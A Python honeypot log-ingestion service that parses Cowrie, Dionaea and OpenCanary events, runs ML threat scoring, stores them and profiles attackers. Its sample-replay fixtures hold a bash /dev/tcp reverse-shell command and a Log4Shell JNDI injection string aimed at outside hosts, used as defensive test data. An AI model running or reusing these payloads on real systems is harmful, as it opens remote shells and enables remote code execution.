import json
import uuid
from datetime import datetime, timezone
from typing import Dict, Any, List, Optional
from app.database import get_db_connection
from app.services.ai_detector import ai_detector
from app.services.event_broadcaster import broadcast_event
from app.services.deception_engine import deception_engine

VALID_COLLECTION_TIERS = {
    "LIVE_SENSOR",
    "LIVE_HONEYPOT",
    "REPLAYED_LOG",
    "GENERATED_TRAFFIC",
    "SIMULATED_EVENT"
}

def sanitize_utf8(val: Any) -> str:
    """Sanitizes text to guaranteed valid UTF-8, replacing illegal surrogates or corrupted byte sequences."""
    if not isinstance(val, str):
        val = str(val)
    return val.encode("utf-8", errors="replace").decode("utf-8")

class HoneypotCollectorService:
    """
    Production-grade Log Ingestion & Stream Processing Engine for Live Honeypots:
    - Cowrie (SSH/Telnet)
    - Dionaea (Multi-protocol: SMB, HTTP, MySQL, MSSQL)
    - OpenCanary (Modular service honeypot)
    """

    def __init__(self):
        self.stats = {
            "total_lines_read": 0,
            "events_persisted": 0,
            "threats_flagged": 0,
            "parse_errors": 0
        }

    def parse_cowrie_event(self, entry: Dict[str, Any]) -> Optional[Dict[str, Any]]:
        eventid = entry.get("eventid", "")
        src_ip = entry.get("src_ip", "0.0.0.0")
        timestamp = entry.get("timestamp", datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S"))
        session_id = entry.get("session", f"SES-{uuid.uuid4().hex[:6].upper()}")

        if "login" in eventid:
            user = entry.get("username", "unknown")
            pwd = entry.get("password", "unknown")
            is_success = "success" in eventid
            raw_payload = f"SSH Auth: user='{user}', password='{pwd}', protocol=SSH-2.0"
            return {
                "source_ip": src_ip,
                "targeted_honeypot": "Cowrie SSH Decoy",
                "service": "SSH",
                "event_type": f"SSH {'Successful' if is_success else 'Failed'} Auth ({user}:{pwd})",
                "session_id": session_id,
                "raw_payload": raw_payload,
                "protocol": "TCP",
                "port": 22,
                "mitre_technique": "T1110.001" if not is_success else "T1078",
                "credential": {"username": user, "password": pwd}
            }

        elif "command" in eventid:
            cmd = entry.get("input", "")
            raw_payload = f"Shell Command: {cmd}"
            return {
                "source_ip": src_ip,
                "targeted_honeypot": "Cowrie SSH Decoy",
                "service": "SSH",
                "event_type": f"Decoy Interactive Shell Command Execution",
                "session_id": session_id,
                "raw_payload": raw_payload,
                "command": cmd,
                "protocol": "TCP",
                "port": 22,
                "mitre_technique": "T1059.004"
            }

        elif "file_download" in eventid:
            url = entry.get("url", "")
            raw_payload = f"Payload Dropper Fetch: {url}"
            return {
                "source_ip": src_ip,
                "targeted_honeypot": "Cowrie SSH Decoy",
                "service": "SSH",
                "event_type": "Adversary Payload Dropper Staged Download",
                "session_id": session_id,
                "raw_payload": raw_payload,
                "protocol": "TCP",
                "port": 22,
                "mitre_technique": "T1105"
            }

        return None

    def parse_dionaea_event(self, entry: Dict[str, Any]) -> Optional[Dict[str, Any]]:
        src_ip = entry.get("remote_host", entry.get("src_ip", "0.0.0.0"))
        service = entry.get("connection_type", entry.get("service", "HTTP")).upper()
        session_id = f"SES-DIO-{uuid.uuid4().hex[:6].upper()}"
        port = int(entry.get("local_port", entry.get("dst_port", 8080)))
        payload = entry.get("payload", entry.get("raw_payload", "Inbound Dionaea Connection"))

        return {
            "source_ip": src_ip,
            "targeted_honeypot": "Dionaea Malware Decoy",
            "service": service,
            "event_type": f"Dionaea {service} Inbound Exploit Probe",
            "session_id": session_id,
            "raw_payload": str(payload),
            "protocol": "TCP",
            "port": port,
            "mitre_technique": "T1190"
        }

    def parse_opencanary_event(self, entry: Dict[str, Any]) -> Optional[Dict[str, Any]]:
        src_ip = entry.get("src_host", "0.0.0.0")
        logdata = entry.get("logdata", {})
        logtype = entry.get("logtype", 0)
        session_id = f"SES-OC-{uuid.uuid4().hex[:6].upper()}"

        svc_map = {1001: ("SSH", 22, "T1110.001"), 2001: ("Telnet", 23, "T1110.001"), 3001: ("HTTP", 80, "T1190"), 4001: ("FTP", 21, "T1110.001")}
        svc, port, mitre = svc_map.get(logtype, ("Generic Decoy", 8080, "T1046"))

        return {
            "source_ip": src_ip,
            "targeted_honeypot": "OpenCanary Sensor Node",
            "service": svc,
            "event_type": f"OpenCanary {svc} Alert Trigger",
            "session_id": session_id,
            "raw_payload": json.dumps(logdata),
            "protocol": "TCP",
            "port": port,
            "mitre_technique": mitre
        }

    def ingest_single_event(self, parsed: Dict[str, Any]) -> Dict[str, Any]:
        self.stats["total_lines_read"] += 1
        now_str = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
        evt_id = f"EVT-HP-{uuid.uuid4().hex[:8].upper()}"

        # 1. Genuine AI/ML Threat Analysis on the raw payload
        raw_val = parsed.get("command") or parsed.get("raw_payload", "")
        payload_to_evaluate = sanitize_utf8(raw_val)
        ml_result = ai_detector.predict_threat(payload_to_evaluate)
        is_malicious = ml_result["is_threat"]

        if is_malicious:
            severity = "critical" if ml_result["confidence"] > 0.85 else "high"
            detection_status = "flagged"
            self.stats["threats_flagged"] += 1
        else:
            severity = "medium" if "Failed" in str(parsed.get("event_type", "")) else "low"
            detection_status = "observed"

        # 2. Relational Database Commit & Provenance Integrity Verification
        raw_tier = sanitize_utf8(parsed.get("collection_tier", "LIVE_HONEYPOT"))
        if raw_tier not in VALID_COLLECTION_TIERS:
            raw_tier = "GENERATED_TRAFFIC"

        # Prevent untrusted external log payloads from falsely claiming physical host sensor origin
        is_internal_sensor = bool(parsed.get("_internal_sensor_verified", False))
        if raw_tier == "LIVE_SENSOR" and not is_internal_sensor:
            if parsed.get("service") != "Honeytoken" and "Live Socket Sensor" not in str(parsed.get("targeted_honeypot", "")):
                raw_tier = "LIVE_HONEYPOT"
        collection_tier = raw_tier

        session_id = sanitize_utf8(parsed.get("session_id") or f"SES-HP-{uuid.uuid4().hex[:6].upper()}")
        source_ip = sanitize_utf8(parsed.get("source_ip", "0.0.0.0"))
        targeted_honeypot = sanitize_utf8(parsed.get("targeted_honeypot", "Honeypot Decoy"))
        service = sanitize_utf8(parsed.get("service", "GENERIC"))
        event_type = sanitize_utf8(parsed.get("event_type", "Observed Probe"))
        raw_payload = sanitize_utf8(parsed.get("raw_payload", ""))

        conn = get_db_connection()
        conn.execute(
            """
            INSERT INTO events (id, timestamp, source_ip, source_country, targeted_honeypot, service, event_type, severity, session_id, detection_status, raw_payload, protocol, port, mitre_technique, collection_tier)
            VALUES (?, ?, ?, 'External Feed', ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            (
                evt_id, now_str, source_ip,
                targeted_honeypot, service,
                event_type, severity, session_id,
                detection_status, raw_payload,
                parsed.get("protocol", "TCP"), parsed.get("port", 22),
                parsed.get("mitre_technique", "T1046"), collection_tier
            )
        )

        # 3. Update Attacker Profiles Table
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM attacker_profiles WHERE ip = ?", (source_ip,))
        profile = cursor.fetchone()

        if profile:
            new_sessions = profile["session_count"] + 1
            risk_inc = 15 if is_malicious else 5
            new_risk = min(100, profile["risk_score"] + risk_inc)
            threat_level = "CRITICAL" if new_risk >= 85 else ("HIGH" if new_risk >= 65 else "MEDIUM")
            cursor.execute(
                "UPDATE attacker_profiles SET last_seen = ?, session_count = ?, risk_score = ?, threat_level = ? WHERE ip = ?",
                (now_str, new_sessions, new_risk, threat_level, source_ip)
            )
        else:
            prof_id = f"ATK-{uuid.uuid4().hex[:6].upper()}"
            init_risk = 80 if is_malicious else 40
            cursor.execute(
                """
                INSERT INTO attacker_profiles (id, ip, country, city, first_seen, last_seen, risk_score, threat_level, services_targeted, attempted_credentials, commands_observed, suspicious_requests, behavioral_patterns, mitre_techniques, session_count, asn, reputation)
                VALUES (?, ?, 'Unknown', 'Unknown', ?, ?, ?, ?, ?, '[]', '[]', '[]', '[]', ?, 1, 'AS15169', 'Hostile Ingress')
                """,
                (
                    prof_id, source_ip, now_str, now_str, init_risk,
                    "CRITICAL" if init_risk >= 80 else "MEDIUM",
                    json.dumps([service]),
                    json.dumps([parsed.get("mitre_technique", "T1046")])
                )
            )

        # 4. Commit to SQLite (Post-Persistence Guarantee)
        conn.commit()
        conn.close()
        self.stats["events_persisted"] += 1

        # 5. Broadcast to WebSocket Subscribers
        event_dict = {
            "id": evt_id,
            "timestamp": now_str,
            "source_ip": source_ip,
            "source_country": "External Feed",
            "targeted_honeypot": targeted_honeypot,
            "service": service,
            "event_type": event_type,
            "severity": severity,
            "session_id": session_id,
            "detection_status": detection_status,
            "raw_payload": raw_payload,
            "protocol": parsed.get("protocol", "TCP"),
            "port": parsed.get("port", 22),
            "mitre_technique": parsed.get("mitre_technique", "T1046"),
            "collection_tier": collection_tier
        }
        broadcast_event(event_dict)

        # 6. Autonomous Adaptive Deception Trigger if Malicious or Flagged Technique
        if is_malicious or severity == "critical" or parsed.get("mitre_technique") in ["T1190", "T1059.004", "T1110.001", "T1105", "T1078"]:
            deception_engine.evaluate_and_select_strategy(
                target_ip=source_ip,
                service=service,
                mitre_technique=parsed.get("mitre_technique", "T1046"),
                ml_confidence=ml_result["confidence"],
                payload=payload_to_evaluate,
                session_count=new_sessions if profile else 1,
                risk_score=new_risk if profile else 50,
                session_id=session_id
            )

        return {
            "event_id": evt_id,
            "severity": severity,
            "ml_threat": is_malicious,
            "confidence": ml_result["confidence"],
            "persisted": True
        }

    def ingest_raw_log(self, source: str, log_data: str) -> Dict[str, Any]:
        """Ingests raw JSON string or multiline text from Cowrie, Dionaea, or OpenCanary."""
        results = []
        for line in log_data.strip().split("\n"):
            line = line.strip()
            if not line:
                continue
            try:
                entry = json.loads(line) if line.startswith("{") else {"raw_payload": line}
                parsed = None
                src_lower = source.lower()
                if "cowrie" in src_lower:
                    parsed = self.parse_cowrie_event(entry) or self.parse_cowrie_event({"eventid": "cowrie.command.input", "input": line, "src_ip": "198.51.100.12"})
                elif "dionaea" in src_lower:
                    parsed = self.parse_dionaea_event(entry)
                elif "opencanary" in src_lower:
                    parsed = self.parse_opencanary_event(entry)
                else:
                    parsed = {
                        "source_ip": entry.get("src_ip", "198.51.100.55"),
                        "targeted_honeypot": "Generic Sensor Node",
                        "service": "TCP",
                        "event_type": "Generic Ingress Telemetry",
                        "session_id": f"SES-{uuid.uuid4().hex[:6].upper()}",
                        "raw_payload": line,
                        "protocol": "TCP",
                        "port": 80,
                        "mitre_technique": "T1046"
                    }

                if parsed:
                    if "collection_tier" not in parsed:
                        parsed["collection_tier"] = "REPLAYED_LOG" if "replay" in source.lower() else "LIVE_HONEYPOT"
                    res = self.ingest_single_event(parsed)
                    results.append(res)
            except Exception as e:
                self.stats["parse_errors"] += 1

        return {
            "success": True,
            "events_ingested": len(results),
            "details": results
        }

    def replay_sample_session(self) -> Dict[str, Any]:
        """Replays realistic honeypot captures to demonstrate real ingestion & ML classification."""
        sample_logs = [
            # 1. Cowrie Failed Brute Force Attempt
            json.dumps({
                "eventid": "cowrie.login.failed",
                "src_ip": "185.220.101.42",
                "username": "root",
                "password": "password123",
                "timestamp": datetime.now(timezone.utc).isoformat(),
                "session": "a7b3c2d1e0f9"
            }),
            # 2. Cowrie Reverse Shell Injection (Malicious RCE)
            json.dumps({
                "eventid": "cowrie.command.input",
                "src_ip": "185.220.101.42",
                "input": "bash -i >& /dev/tcp/185.220.101.42/4444 0>&1",
                "timestamp": datetime.now(timezone.utc).isoformat(),
                "session": "a7b3c2d1e0f9"
            }),
            # 3. Dionaea HTTP Log4Shell Probe
            json.dumps({
                "connection_type": "HTTP",
                "remote_host": "203.0.113.195",
                "local_port": 8080,
                "payload": "GET / HTTP/1.1\r\nUser-Agent: ${jndi:ldap://203.0.113.195:1389/Exploit}\r\n"
            }),
            # 4. Cowrie Benign Admin Command
            json.dumps({
                "eventid": "cowrie.command.input",
                "src_ip": "10.0.0.15",
                "input": "uname -a; df -h; uptime",
                "timestamp": datetime.now(timezone.utc).isoformat(),
                "session": "b8c4d3e2f1a0"
            }),
            # 5. OpenCanary Port Sweep Probe
            json.dumps({
                "logtype": 1001,
                "src_host": "192.0.2.88",
                "logdata": {"USERNAME": "admin", "PASSWORD": "admin_password"}
            })
        ]

        results = []
        for line in sample_logs:
            res = self.ingest_raw_log("replay_session", line)
            results.extend(res.get("details", []))

        return {
            "success": True,
            "replayed_events": len(results),
            "stats": self.stats,
            "results": results
        }

honeypot_collector = HoneypotCollectorService()
